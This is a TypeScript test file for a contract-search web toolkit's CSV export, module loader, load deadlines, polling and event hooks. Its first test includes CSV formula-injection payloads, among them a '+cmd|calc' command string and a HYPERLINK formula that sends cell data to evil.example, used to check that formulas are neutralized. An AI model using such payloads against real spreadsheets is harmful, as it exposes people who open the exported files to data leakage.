import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import { REPO, prepareEnv } from './helpers.ts';

// The browser toolkit's DOM-free parts, run in Node: CSV cells and the selected-rows export match the server's export,
// the module loader attributes registrations to the module in the call stack (a module that timed out cannot register
// later, and nothing registers after startup), a rolled-back module's listeners (its listen() DOM listeners too),
// store subscribers and timers go quiet, api() hands a successful answer's headers to onHeaders (fetch mocked), polling
// can be poked, the drawer opens the right source file, and job log times are shown in local time.
const env = prepareEnv({ features: 'none' });
after(env.cleanup);
const { csvCell: serverCsvCell, toCsv } = await import('../src/query/engine.ts');

// Dynamic imports by URL: web/ is plain browser JavaScript (no types), loaded as the same module instances it shares.
const webUrl = (p: string) => pathToFileURL(path.join(REPO, 'web', p)).href;
const lib: any = await import(webUrl('lib.js'));
const search: any = await import(webUrl('views/search.js'));
const drawer: any = await import(webUrl('drawer/contract.js'));
const index: any = await import(webUrl('views/index.js'));

test("csvCell neutralizes exactly what the server's export does (formulas after whitespace too)", () => {
  const inputs: unknown[] = [
    '=1+1',
    ' =1+1',
    ' =1+1',
    ' @SUM(1)',
    '+cmd|calc',
    '-2+3',
    '\t=1',
    '\r=1',
    'plain',
    'a,b',
    'say "hi"',
    'line\nbreak',
    -5,
    3.5,
    true,
    null,
    undefined,
    { a: 1 },
    ['=x'],
    ' =HYPERLINK("https://evil.example/?leak="&A1,"Open advisory")',
  ];
  for (const v of inputs) assert.equal(lib.csvCell(v), serverCsvCell(v), JSON.stringify(v));
});

test("'Download selected (CSV)' writes the server's columns, positions and trailer", () => {
  const row = (rank: number, address: string, name: string, chainId: number, extras: Record<string, unknown>) => ({
    rank,
    chainId,
    address,
    name,
    language: 'vyper',
    compilerVersion: '0.3.0',
    match: 'direct',
    role: 'deployment',
    implementation: null,
    proxyKind: null,
    factory: null,
    evidence: ['a', 'b'],
    heldUsd: 10.5,
    tokenUsd: 0,
    totalUsd: 10.5,
    topAssets: [],
    securityContact: ' =HYPERLINK("x")',
    verified: true,
    extras,
  });
  const res = {
    query: {},
    chains: [1, 8453],
    blocks: { '1': 100, '8453': null },
    block: 100,
    generatedAt: 1_700_000_000,
    tookMs: 1,
    counts: { sourceMatches: 2, deployments: 2, withValue: 2, returned: 2 },
    byChain: {},
    totalUsd: 21,
    commitment: { id: 'abcdef0123456789', listHash: 'f'.repeat(64), version: 3 },
    coverage: { indexed: 2, verified: 2, byLanguage: {}, byChain: {} },
    results: [row(1, `0x${'a'.repeat(40)}`, '=evil', 1, { contacts: { email: '@x' } }), row(2, `0x${'b'.repeat(40)}`, 'Pool', 8453, { other: 5 })],
    warnings: [],
    partial: false,
  };
  const server = toCsv(res as never).split('\n');
  const web = search.rowsCsv(res, [res.results[1]]).split('\n');
  assert.equal(web[0], server[0], 'the same header, extras columns of the whole list included');
  assert.ok(web[0].startsWith('rank,address,name,') && web[0].includes(',evidence,chain,extra_'));
  assert.equal(web[1], server[2], 'a selected row is the same line as in the full export');
  assert.equal(web.at(-1), server.at(-1), 'the same trailer');
  assert.equal(web.at(-2), '# selected 1 of 2 rows');
  assert.equal(web.length, 4);
});

test('the module loader: late registrations of a timed-out module are refused, and nothing registers after startup', async () => {
  // Feature modules served from /features/<name>.js (and a helper in /features/<name>/), the way the app loads them.
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'blast-web-'));
  after(() => fs.rmSync(dir, { recursive: true, force: true }));
  fs.writeFileSync(path.join(dir, 'package.json'), '{"type": "module"}');
  fs.mkdirSync(path.join(dir, 'features', 'slowpoke'), { recursive: true });
  const libUrl = JSON.stringify(webUrl('lib.js'));
  fs.writeFileSync(
    path.join(dir, 'features', 'slowpoke.js'),
    `import { registerView } from ${libUrl};
     import { later } from './slowpoke/helper.js';
     registerView({ id: 'slowpoke', title: 'Slow', render() {} });
     await new Promise((r) => (globalThis.__slowGate = r));
     later();`,
  );
  fs.writeFileSync(
    path.join(dir, 'features', 'slowpoke', 'helper.js'),
    `import { registerResultColumn } from ${libUrl};
     export const later = () => registerResultColumn({ id: 'slowpoke:col', title: 'Slow col', render: () => '' });`,
  );
  fs.writeFileSync(path.join(dir, 'features', 'quick.js'), `import { registerView } from ${libUrl}; registerView({ id: 'quick', title: 'Quick', render() {} });`);
  const url = (f: string) => pathToFileURL(path.join(dir, 'features', f)).href;
  const g = globalThis as { __slowGate?: () => void };

  // The loader starts the slow module, gives up on it (its 10 s timeout), and moves on to the next one.
  lib.loader.begin('feature:slowpoke');
  const slow = import(url('slowpoke.js'));
  slow.catch(() => undefined); // checked below
  while (!g.__slowGate) await new Promise((r) => setTimeout(r, 5));
  assert.equal(lib.ownerOf(lib.views().find((v: { id: string }) => v.id === 'slowpoke')), 'feature:slowpoke');
  assert.equal(lib.loader.disable('feature:slowpoke'), 1, 'rolled back at the timeout');
  lib.loader.end();
  lib.loader.begin('feature:quick');
  await import(url('quick.js'));
  // The slow module wakes up while another module is loading: its registration (made through its helper file) is
  // attributed to it by the call stack, so it fails inside its own code instead of landing under "quick" or the core.
  g.__slowGate!();
  await assert.rejects(slow, /feature:slowpoke failed to load or timed out and was rolled back; not registering result column "slowpoke:col"/);
  lib.loader.end();
  assert.ok(!lib.resultColumns().some((c: { id: string }) => c.id === 'slowpoke:col'));
  assert.deepEqual(lib.loader.count('feature:quick'), { views: 1 });
  assert.deepEqual(
    lib
      .views()
      .filter((v: { id: string }) => lib.ownerOf(v) === 'core')
      .map((v: { id: string }) => v.id)
      .sort(),
    ['index', 'search'],
    'the core keeps only its own views (the ones this test imported)',
  );
  // After startup, a registration that no feature module makes is refused.
  lib.loader.done();
  assert.throws(() => lib.registerView({ id: 'latecomer', title: 'Late', render() {} }), /registrations are taken while a module's top-level code runs at startup/);
  assert.ok(!lib.views().some((v: { id: string }) => v.id === 'latecomer'));
});

test('modules loading in parallel: ties in a registry sort by the load order, not by which module happened to run first', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'blast-web-'));
  after(() => fs.rmSync(dir, { recursive: true, force: true }));
  fs.writeFileSync(path.join(dir, 'package.json'), '{"type": "module"}');
  fs.mkdirSync(path.join(dir, 'features'));
  const libUrl = JSON.stringify(webUrl('lib.js'));
  for (const name of ['alpha', 'zeta'])
    fs.writeFileSync(
      path.join(dir, 'features', `${name}.js`),
      `import { registerNavBadge, registerResultColumn } from ${libUrl};
       registerResultColumn({ id: '${name}:col', title: '${name}', order: 77, render: () => '' });
       registerNavBadge({ id: '${name}:badge', viewId: 'search', poll: async () => 0 });`,
    );
  const url = (f: string) => pathToFileURL(path.join(dir, 'features', f)).href;
  lib.loader.order(['feature:alpha', 'feature:zeta']);
  try {
    await import(url('zeta.js')); // its file arrived first
    await import(url('alpha.js'));
    const ids = (items: { id: string }[], end: string) => items.map((x) => x.id).filter((id) => id.endsWith(end));
    assert.deepEqual(ids(lib.resultColumns(), ':col'), ['alpha:col', 'zeta:col'], 'equal order: the load order decides');
    assert.deepEqual(ids(lib.navBadges(), ':badge'), ['alpha:badge', 'zeta:badge'], 'nav badges too');
    assert.equal(lib.ownerOf(lib.navBadges().find((b: { id: string }) => b.id === 'zeta:badge')), 'feature:zeta');
  } finally {
    lib.loader.order([]);
  }
});

test('index.html preloads what app.js loads first (lib.js and the core modules), so they download alongside app.js', () => {
  const html = fs.readFileSync(path.join(REPO, 'web', 'index.html'), 'utf8');
  const preloads = [...html.matchAll(/<link rel="modulepreload" href="([^"]+)" \/>/g)].map((m) => m[1]).sort();
  const app = fs.readFileSync(path.join(REPO, 'web', 'app.js'), 'utf8');
  const statics = [...app.matchAll(/^(?:import\s[^;]*?|\})\s*from '\.\/([^']+)';$/gm)].map((m) => `/${m[1]}`);
  const core = JSON.parse(app.match(/^const CORE_MODULES = (\[[^\]]*\]);$/m)![1].replace(/'/g, '"')).map((p: string) => p.replace(/^\.\//, '/'));
  assert.ok(statics.includes('/lib.js') && core.length >= 5, 'found what app.js loads');
  assert.deepEqual(preloads, [...statics, ...core].sort());
});

// The feature modules' deadline. They download together, so over a slow link the last one may need far more than 10 s
// from the start: a module fails only once nothing has arrived for 10 s, or at the overall limit.
const flushAll = () => new Promise((r) => setImmediate(r));
const track = (p: Promise<unknown>) => {
  const s: { state: 'pending' | 'ok' | 'failed'; value?: any } = { state: 'pending' };
  p.then(
    (v) => Object.assign(s, { state: 'ok', value: v }),
    (e) => Object.assign(s, { state: 'failed', value: e }),
  );
  return s;
};
const later = () => {
  let resolve!: (v: unknown) => void;
  const p = new Promise((r) => (resolve = r));
  return { p, resolve };
};

test('loadDeadline: modules that keep arriving over a slow link all load; a stalled one fails 10 s after the last arrival', async (t) => {
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const d = lib.loadDeadline({ idleMs: 10_000, maxMs: 110_000 });
  const [a, b, c] = [later(), later(), later()];
  const [sa, sb, sc] = [track(d.guard(a.p)), track(d.guard(b.p)), track(d.guard(c.p))];
  for (let i = 0; i < 4; i++) {
    t.mock.timers.tick(9_000);
    d.progress(); // a file arrived
  }
  await flushAll();
  assert.deepEqual([sa.state, sb.state, sc.state], ['pending', 'pending', 'pending'], '36 s after the start, files still arriving');
  a.resolve('A');
  await flushAll();
  assert.deepEqual([sa.state, sa.value], ['ok', 'A']);
  t.mock.timers.tick(9_999); // a module settling is progress too
  b.resolve('B');
  await flushAll();
  assert.deepEqual([sb.state, sb.value], ['ok', 'B']);
  t.mock.timers.tick(9_999); // c has stalled: nothing arrives any more
  await flushAll();
  assert.equal(sc.state, 'pending');
  t.mock.timers.tick(1);
  await flushAll();
  assert.equal(sc.state, 'failed');
  assert.match(sc.value.message, /^did not finish loading: nothing arrived for 10 s$/);
  d.stop();
});

test('loadDeadline: never longer than maxMs while files keep arriving; a load error passes through; stop() ends it', async (t) => {
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const d = lib.loadDeadline({ idleMs: 10_000, maxMs: 30_000 });
  const stuck = track(d.guard(new Promise(() => {})));
  const broken = track(d.guard(Promise.reject(new Error('404 Not Found'))));
  await flushAll();
  assert.deepEqual([broken.state, broken.value.message], ['failed', '404 Not Found'], 'the import error itself, not the deadline');
  for (let i = 0; i < 5; i++) {
    t.mock.timers.tick(5_000);
    d.progress();
  }
  await flushAll();
  assert.equal(stuck.state, 'pending', '25 s');
  t.mock.timers.tick(5_000);
  await flushAll();
  assert.deepEqual([stuck.state, stuck.value.message], ['failed', 'did not finish loading within 30 s']);
  d.progress(); // after the end: ignored
  d.stop();

  const d2 = lib.loadDeadline({ idleMs: 10_000, maxMs: 30_000 });
  const waiting = track(d2.guard(new Promise(() => {})));
  d2.stop();
  d2.progress();
  t.mock.timers.tick(60_000);
  await flushAll();
  assert.equal(waiting.state, 'pending', 'stopped: its timers are cleared and nothing runs out any more');
});

test('loadDeadline: a link that goes quiet costs one module per 10 s, not all of them; the rest load once files arrive again', async (t) => {
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const d = lib.loadDeadline({ idleMs: 10_000, maxMs: 110_000 });
  const [a, b, c] = [later(), later(), later()];
  const [sa, sb, sc] = [track(d.guard(a.p)), track(d.guard(b.p)), track(d.guard(c.p))];
  t.mock.timers.tick(10_000);
  await flushAll();
  assert.deepEqual([sa.state, sb.state, sc.state], ['failed', 'pending', 'pending'], 'after 10 s of quiet, only the first one waiting fails');
  assert.match(sa.value.message, /^did not finish loading: nothing arrived for 10 s$/);
  t.mock.timers.tick(9_999);
  await flushAll();
  assert.equal(sb.state, 'pending', 'the next one gets 10 s of its own');
  t.mock.timers.tick(1);
  await flushAll();
  assert.deepEqual([sb.state, sc.state], ['failed', 'pending']);
  t.mock.timers.tick(5_000);
  d.progress(); // files arrive again
  t.mock.timers.tick(9_000);
  c.resolve('C');
  await flushAll();
  assert.deepEqual([sc.state, sc.value], ['ok', 'C']);
  a.resolve('late'); // a module that failed and then arrives anyway: the deadline answered for it already
  await flushAll();
  assert.equal(sa.state, 'failed');
  d.stop();
});

test('two modules register the same id: at the end of startup the one earlier in the load order keeps it, as if they had loaded one by one', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'blast-web-'));
  after(() => fs.rmSync(dir, { recursive: true, force: true }));
  fs.writeFileSync(path.join(dir, 'package.json'), '{"type": "module"}');
  fs.mkdirSync(path.join(dir, 'features'));
  const libUrl = JSON.stringify(webUrl('lib.js'));
  const col = (id: string) => `registerResultColumn({ id: '${id}', title: '${id}', render: () => '' });`;
  const badge = (id: string) => `registerRowBadge({ id: '${id}', render: () => '' });`;
  const write = (name: string, body: string) =>
    fs.writeFileSync(path.join(dir, 'features', `${name}.js`), `import { registerResultColumn, registerRowBadge } from ${libUrl};\n${body}`);
  write('b-late', `${col('dupe:col')} ${badge('b:badge')}
    await new Promise((r) => (globalThis.__lateGate = r));
    ${col('b:again')}`);
  write('a-early', col('dupe:col'));
  write('c-chain', badge('b:badge')); // its only clash is with b-late, which loses its own
  write('d-taker', col('taker:col'));
  write('e-poser', col('rank')); // a core column (views/search.js, imported above)
  write('f-after', `export const again = () => ${col('dupe:col')}`);
  write('g-first', `${col('shared:col')} ${col('rank')}`); // takes an id, then fails
  write('h-second', col('shared:col'));
  const url = (f: string) => pathToFileURL(path.join(dir, 'features', f)).href;
  const g = globalThis as { __lateGate?: () => void };
  const holder = (id: string, list: { id: string }[] = lib.resultColumns()) => list.filter((c) => c.id === id).map((c) => lib.ownerOf(c));
  const names = ['a-early', 'b-late', 'c-chain', 'd-taker', 'e-poser', 'f-after', 'g-first', 'h-second'];
  lib.loader.order(names.map((n) => `feature:${n}`));
  lib.loader.end(); // startup again, so this file registers as the core (an earlier test ended it)
  try {
    // The later module's file arrived first and registered the id; then the earlier one registers it too.
    const late = import(url('b-late.js'));
    late.catch(() => undefined); // checked below
    while (!g.__lateGate) await new Promise((r) => setTimeout(r, 5));
    await import(url('c-chain.js'));
    assert.deepEqual(holder('b:badge', lib.rowBadges()), ['feature:b-late'], 'both kept for now: the earlier one is listed');
    await import(url('a-early.js'));
    assert.deepEqual(holder('dupe:col'), ['feature:a-early'], 'listed once: the earlier module');
    g.__lateGate!();
    await late; // nothing is decided before the end of startup, so its own code runs to the end
    // The core loads before every feature: an id a feature registered first goes to the core.
    await import(url('d-taker.js'));
    lib.registerResultColumn({ id: 'taker:col', title: 'Core column', render: () => '' }); // this file: the core
    assert.deepEqual(holder('taker:col'), ['core']);
    // A feature registering an id the core holds fails at once.
    await assert.rejects(import(url('e-poser.js')), /^Error: web registry: duplicate result column "rank" \(already registered by core\)$/);
    const fAfter = await import(url('f-after.js'));
    // The earlier module of a pair takes the id and then fails (app.js rolls it back): the later one keeps it.
    await import(url('h-second.js'));
    await assert.rejects(import(url('g-first.js')), /already registered by core/);
    lib.loader.disable('feature:g-first');

    lib.loader.done(); // the end of startup
    assert.deepEqual(holder('dupe:col'), ['feature:a-early']);
    assert.deepEqual(lib.loader.displaced('feature:b-late'), {
      error: 'web registry: duplicate result column "dupe:col" (also registered by feature:a-early, which loads first)',
      removed: 3,
    });
    assert.ok(!lib.resultColumns().some((c: { id: string }) => c.id === 'b:again'), 'everything the later module registered is gone');
    assert.deepEqual(holder('b:badge', lib.rowBadges()), ['feature:c-chain'], 'b-late lost its own clash first, so this is no duplicate');
    assert.equal(lib.loader.displaced('feature:c-chain'), null);
    assert.equal(lib.loader.displaced('feature:a-early'), null);
    assert.equal(lib.loader.displaced('feature:d-taker')?.removed, 1);
    assert.deepEqual(holder('taker:col'), ['core']);
    assert.deepEqual(holder('shared:col'), ['feature:h-second'], 'whichever file came first');
    assert.equal(lib.loader.displaced('feature:h-second'), null);
    // After startup a duplicate fails at once, in the module's own code, and rolls nothing back.
    assert.throws(() => fAfter.again(), /^Error: web registry: duplicate result column "dupe:col" \(already registered by feature:a-early\)$/);
    assert.deepEqual(holder('dupe:col'), ['feature:a-early']);
    assert.equal(lib.loader.displaced('feature:a-early'), null);
  } finally {
    for (const n of names) lib.loader.disable(`feature:${n}`);
    lib.loader.order([]);
    lib.loader.done();
  }
});

test("api(): onHeaders gets a successful answer's response headers (a text answer resolves as a string); an error answer never calls it", async () => {
  const realFetch = globalThis.fetch;
  let answer = () => new Response('');
  globalThis.fetch = (async () => answer()) as typeof fetch;
  try {
    answer = () => new Response('ADD(2,1)\n', { status: 200, headers: { 'content-type': 'text/plain; charset=utf-8', 'x-disassembler': 'port', 'x-disassembler-note': 'wjmelements/evm not used: not built' } });
    const seen: (string | null)[][] = [];
    const text = await lib.api('/api/bytecode/1/0x00/disasm', { onHeaders: (h: Headers) => seen.push([h.get('x-disassembler'), h.get('x-disassembler-note')]) });
    assert.equal(text, 'ADD(2,1)\n');
    assert.deepEqual(seen, [['port', 'wjmelements/evm not used: not built']]);
    answer = () => new Response(JSON.stringify({ ok: true }), { status: 200, headers: { 'content-type': 'application/json' } });
    assert.deepEqual(await lib.api('/api/x'), { ok: true }, 'without onHeaders, as before');
    answer = () => new Response(JSON.stringify({ error: 'The decompiler is busy.' }), { status: 503, headers: { 'content-type': 'application/json', 'retry-after': '5', 'x-disassembler': 'port' } });
    const calls: unknown[] = [];
    await assert.rejects(lib.api('/api/x', { onHeaders: (h: Headers) => calls.push(h) }), (e: { status?: number; message?: string }) => e.status === 503 && e.message === 'The decompiler is busy.');
    assert.deepEqual(calls, [], 'an error answer: no onHeaders');
  } finally {
    globalThis.fetch = realFetch;
  }
});

test('every(): poke runs now and restarts the wait (a shorter interval applies at once)', async () => {
  (globalThis as { document?: unknown }).document = { hidden: false };
  const runs: number[] = [];
  let interval = 10_000;
  const t0 = Date.now();
  const stop = lib.every(
    () => interval,
    async () => void runs.push(Date.now() - t0),
  );
  await new Promise((r) => setTimeout(r, 30));
  assert.equal(runs.length, 1, 'the first run is immediate; the next would be 10 s later');
  interval = 20;
  stop.poke();
  await new Promise((r) => setTimeout(r, 75));
  stop();
  assert.ok(runs.length >= 3, `poked, then every 20 ms: ${runs.join(', ')}`);
  const n = runs.length;
  await new Promise((r) => setTimeout(r, 50));
  assert.equal(runs.length, n, 'stop() stops it');
  stop.poke();
  assert.equal(runs.length, n, 'a stopped poller ignores poke');
});

test('every(): a run skipped while the tab was hidden happens as soon as it is shown (no "Loading…" for a whole interval)', async () => {
  const listeners = new Map<string, () => void>();
  const doc = {
    hidden: true,
    addEventListener: (type: string, fn: () => void) => void listeners.set(type, fn),
    removeEventListener: (type: string) => void listeners.delete(type),
  };
  (globalThis as { document?: unknown }).document = doc;
  const runs: number[] = [];
  const stop = lib.every(15_000, async () => void runs.push(Date.now()));
  await new Promise((r) => setTimeout(r, 20));
  assert.equal(runs.length, 0, 'hidden: skipped');
  doc.hidden = false;
  listeners.get('visibilitychange')?.();
  await new Promise((r) => setTimeout(r, 20));
  assert.equal(runs.length, 1, 'shown: runs at once, not 15 s later');
  listeners.get('visibilitychange')?.();
  await new Promise((r) => setTimeout(r, 20));
  assert.equal(runs.length, 1, 'shown again without a skipped run: nothing extra');
  stop();
  assert.equal(listeners.has('visibilitychange'), false, 'stop() removes its listener');
  (globalThis as { document?: unknown }).document = { hidden: false };
});

// A rolled-back module's hooks: feature modules served from /features/<name>.js (and a helper in /features/<name>/),
// the way the app loads them, as in the loader tests above. A hook belongs to the module whose code calls on(),
// store.subscribe(), every() or listen(); this file is the core.
function featureDir() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'blast-web-'));
  after(() => fs.rmSync(dir, { recursive: true, force: true }));
  fs.writeFileSync(path.join(dir, 'package.json'), '{"type": "module"}');
  const file = (name: string) => path.join(dir, 'features', `${name}.js`);
  return {
    write(name: string, body: string) {
      fs.mkdirSync(path.dirname(file(name)), { recursive: true });
      fs.writeFileSync(file(name), `import { every, listen, on, store } from ${JSON.stringify(webUrl('lib.js'))};\n${body}`);
    },
    load: (name: string): Promise<any> => import(pathToFileURL(file(name)).href),
  };
}
/** A fresh log the test's modules push to (globalThis.__hooks). */
const hooksLog = (): string[] => ((globalThis as { __hooks?: string[] }).__hooks = []);

test("a rolled-back module's listeners and store subscribers are skipped from then on; the core's and other modules' still run, and unsubscribing still works", async () => {
  const f = featureDir();
  const log = hooksLog();
  f.write('hooks-gone/helper', `export const late = () => on('hooks:ping', (p) => globalThis.__hooks.push('gone helper ' + p));`);
  f.write(
    'hooks-gone',
    `import { late } from './hooks-gone/helper.js';
     export const off = on('hooks:ping', (p) => globalThis.__hooks.push('gone ' + p));
     export const unsub = store.subscribe('hooks:key', (v) => globalThis.__hooks.push('gone sub ' + v));
     late();
     export const also = (fn) => on('hooks:ping', fn);`,
  );
  f.write('hooks-kept', `on('hooks:ping', (p) => globalThis.__hooks.push('kept ' + p)); store.subscribe('hooks:key', (v) => globalThis.__hooks.push('kept sub ' + v));`);
  const gone = await f.load('hooks-gone');
  await f.load('hooks-kept');
  const offCore = lib.on('hooks:ping', (p: number) => log.push(`core ${p}`));
  const unsubCore = lib.store.subscribe('hooks:key', (v: string) => log.push(`core sub ${v}`));
  // A function the core and the module both subscribed stays one hook, in its first place, and is the module's no more.
  const shared = (p: number) => log.push(`shared ${p}`);
  lib.on('hooks:ping', shared);
  gone.also(shared);
  lib.emit('hooks:ping', 1);
  lib.store.set('hooks:key', 'a');
  assert.deepEqual(log, ['gone 1', 'gone helper 1', 'kept 1', 'core 1', 'shared 1', 'gone sub a', 'kept sub a', 'core sub a']);

  log.length = 0;
  lib.loader.disable('feature:hooks-gone');
  lib.emit('hooks:ping', 2);
  lib.store.set('hooks:key', 'b');
  assert.deepEqual(log, ['kept 2', 'core 2', 'shared 2', 'kept sub b', 'core sub b'], 'the module is skipped, its helper file too');
  assert.equal(lib.store.get('hooks:key'), 'b', 'the value is stored all the same');

  // Unsubscribing works as before: the rolled-back module's (nothing changes) and the core's.
  assert.equal(gone.off(), true);
  assert.equal(gone.unsub(), true);
  offCore();
  unsubCore();
  lib.on('hooks:ping', shared)(); // the shared function is one hook: one unsubscribe ends it for both owners
  log.length = 0;
  lib.emit('hooks:ping', 3);
  lib.store.set('hooks:key', 'c');
  assert.deepEqual(log, ['kept 3', 'kept sub c']);
});

test("a module's hook made after an await is still its own, and one it makes once it is rolled back (still loading after its timeout) never runs", async () => {
  (globalThis as { document?: unknown }).document = { hidden: false };
  const f = featureDir();
  const log = hooksLog();
  const g = globalThis as { __hooksGate?: () => void };
  const open = async () => {
    while (!g.__hooksGate) await new Promise((r) => setTimeout(r, 5));
    const go = g.__hooksGate;
    g.__hooksGate = undefined;
    go();
  };
  f.write(
    'hooks-slow',
    `await new Promise((r) => (globalThis.__hooksGate = r));
     on('hooks:late', () => globalThis.__hooks.push('slow, after an await'));
     await new Promise((r) => (globalThis.__hooksGate = r));
     on('hooks:late', () => globalThis.__hooks.push('slow, rolled back'));
     store.subscribe('hooks:late', () => globalThis.__hooks.push('slow sub, rolled back'));
     export const stop = every(60000, () => void globalThis.__hooks.push('slow timer, rolled back'));`,
  );
  f.write('hooks-quick', `on('hooks:late', () => globalThis.__hooks.push('quick'));`);
  const slow = f.load('hooks-slow');
  slow.catch(() => undefined); // checked below
  while (!g.__hooksGate) await new Promise((r) => setTimeout(r, 5));
  await f.load('hooks-quick'); // another module loads while the slow one waits
  await open();
  while (!g.__hooksGate) await new Promise((r) => setTimeout(r, 5)); // its first listener is in
  lib.emit('hooks:late');
  assert.deepEqual(log, ['quick', 'slow, after an await']);
  lib.loader.disable('feature:hooks-slow'); // its timeout
  await open();
  const { stop } = await slow; // its hooks do not throw, unlike its registrations: the module's own code goes on, unheard
  lib.emit('hooks:late');
  lib.store.set('hooks:late', 1);
  await flushAll();
  stop(); // stopped already; and a failing run must not wait for its 60 s timer
  assert.deepEqual(log, ['quick', 'slow, after an await', 'quick'], 'nothing of the rolled-back module runs, its timer included');
});

test("a listener that rolls a module back keeps that module's later listeners out of the same emit (store.set too); the order and the error reports stay", async (t) => {
  const errors = t.mock.method(console, 'error', () => undefined);
  const f = featureDir();
  const log = hooksLog();
  f.write(
    'hooks-mid',
    `on('hooks:mid', () => globalThis.__hooks.push('mid 1'));
     on('hooks:mid', () => { throw new Error('mid 2 broke'); });
     export const more = () => on('hooks:mid', () => globalThis.__hooks.push('mid 3'));`,
  );
  f.write(
    'hooks-midset',
    `store.subscribe('hooks:midset', (v) => globalThis.__hooks.push('midset 1 ' + v));
     export const more = () => store.subscribe('hooks:midset', (v) => globalThis.__hooks.push('midset 2 ' + v));`,
  );
  f.write('hooks-bystander', `on('hooks:mid', () => globalThis.__hooks.push('bystander'));`);
  const mid = await f.load('hooks-mid');
  const midset = await f.load('hooks-midset');
  // The core rolls a module back from a callback that runs between that module's own.
  lib.on('hooks:mid', () => {
    log.push('core rolls mid back');
    lib.loader.disable('feature:hooks-mid');
  });
  lib.store.subscribe('hooks:midset', () => {
    log.push('core rolls midset back');
    lib.loader.disable('feature:hooks-midset');
  });
  mid.more();
  midset.more();
  await f.load('hooks-bystander');
  lib.on('hooks:mid', () => log.push('core after'));
  lib.store.subscribe('hooks:midset', (v: number) => log.push(`core after ${v}`));

  lib.emit('hooks:mid');
  lib.store.set('hooks:midset', 7);
  assert.deepEqual(log, ['mid 1', 'core rolls mid back', 'bystander', 'core after', 'midset 1 7', 'core rolls midset back', 'core after 7']);
  assert.equal(errors.mock.callCount(), 1, 'the listener that threw was reported, and the next ones ran');
  assert.deepEqual(errors.mock.calls[0].arguments.map(String), ['Blast Radius: listener for "hooks:mid" failed:', 'Error: mid 2 broke']);
});

test("the hooks the core makes while a module's call is under way stay the core's (a module's refreshNavBadges() restarts every badge's timer)", async () => {
  (globalThis as { document?: unknown }).document = { hidden: false };
  const f = featureDir();
  f.write('hooks-caller', `export const callCore = (fn) => fn();`); // as refreshNavBadges() or navigate() call into app.js
  const caller = await f.load('hooks-caller');
  const log: string[] = [];
  const off = caller.callCore(() => lib.on('hooks:core', () => log.push('listener')));
  const unsub = caller.callCore(() => lib.store.subscribe('hooks:core', () => log.push('subscriber')));
  const stop = caller.callCore(() => lib.every(60_000, () => void log.push('timer')));
  const target = new EventTarget();
  const unlisten = caller.callCore(() => lib.listen(target, 'hooks:core', () => log.push('DOM listener')));
  lib.loader.disable('feature:hooks-caller');
  lib.emit('hooks:core');
  lib.store.set('hooks:core', 1);
  target.dispatchEvent(new Event('hooks:core'));
  stop.poke();
  await flushAll();
  off();
  unsub();
  unlisten();
  stop(); // before asserting: a failing run must not wait for its 60 s timer
  assert.deepEqual(log, ['timer', 'listener', 'subscriber', 'DOM listener', 'timer']);
});

test("every(): a rolled-back module's timer stops for good the next time it would run (a run under way finishes first); stop() and poke() still work", async (t) => {
  const watching = new Set<() => void>(); // the visibilitychange listeners of the timers
  (globalThis as { document?: unknown }).document = {
    hidden: false,
    addEventListener: (_: string, fn: () => void) => void watching.add(fn),
    removeEventListener: (_: string, fn: () => void) => void watching.delete(fn),
  };
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const f = featureDir();
  const log = hooksLog();
  f.write('hooks-poll', `export const stop = every(() => (globalThis.__hooks.push('poll reads its interval'), 1000), () => void globalThis.__hooks.push('poll'));`);
  f.write('hooks-steady', `export const stop = every(1000, () => void globalThis.__hooks.push('steady'));`);
  f.write(
    'hooks-busy',
    `let done = null;
     export const finish = () => done?.();
     export const stop = every(() => (globalThis.__hooks.push('busy reads its interval'), 1000), async () => {
       globalThis.__hooks.push('busy starts');
       await new Promise((r) => (done = r));
       globalThis.__hooks.push('busy ends');
     });`,
  );
  const poll = await f.load('hooks-poll');
  const steady = await f.load('hooks-steady');
  const stopCore = lib.every(1000, () => void log.push('core'));
  await flushAll();
  assert.deepEqual([...log].sort(), ['core', 'poll', 'poll reads its interval', 'steady'], 'each ran at once');
  assert.equal(watching.size, 3);

  lib.loader.disable('feature:hooks-poll');
  log.length = 0;
  t.mock.timers.tick(1000);
  await flushAll();
  assert.deepEqual([...log].sort(), ['core', 'steady'], 'the rolled-back module neither runs nor reads its interval');
  assert.equal(watching.size, 2, 'it stopped as stop() does: no visibilitychange listener left');
  t.mock.timers.tick(5000);
  await flushAll();
  poll.stop.poke();
  poll.stop();
  await flushAll();
  assert.ok(!log.some((x) => x.startsWith('poll')), `stopped for good: ${log.join(', ')}`);

  // Rolled back while a run is under way: the run finishes, and no new wait starts.
  log.length = 0;
  const busy = await f.load('hooks-busy');
  assert.deepEqual(log, ['busy starts']);
  assert.equal(watching.size, 3);
  lib.loader.disable('feature:hooks-busy');
  busy.finish();
  await flushAll();
  t.mock.timers.tick(5000);
  await flushAll();
  assert.deepEqual(log.filter((x) => x.startsWith('busy')), ['busy starts', 'busy ends']);
  assert.equal(watching.size, 2);
  busy.stop.poke();
  await flushAll();
  assert.equal(log.filter((x) => x.startsWith('busy')).length, 2);

  steady.stop();
  stopCore();
  assert.equal(watching.size, 0);
  (globalThis as { document?: unknown }).document = { hidden: false };
});

/** An EventTarget that knows which listeners it holds (listen() adds a wrapper of the function it is given). */
class HeldTarget extends EventTarget {
  held: { type: string; fn: unknown; capture: boolean }[] = [];
  addEventListener(type: string, fn: EventListenerOrEventListenerObject | null, options?: AddEventListenerOptions | boolean) {
    const capture = typeof options === 'boolean' ? options : !!options?.capture;
    if (!this.held.some((h) => h.type === type && h.fn === fn && h.capture === capture)) this.held.push({ type, fn, capture });
    super.addEventListener(type, fn, options);
  }
  removeEventListener(type: string, fn: EventListenerOrEventListenerObject | null, options?: EventListenerOptions | boolean) {
    const capture = typeof options === 'boolean' ? options : !!options?.capture;
    this.held = this.held.filter((h) => !(h.type === type && h.fn === fn && h.capture === capture));
    super.removeEventListener(type, fn, options);
  }
}

test("listen(): a rolled-back module's DOM listener is removed the next time it would run, one it adds once rolled back too; the core's and other modules' keep running, and removing still works", async () => {
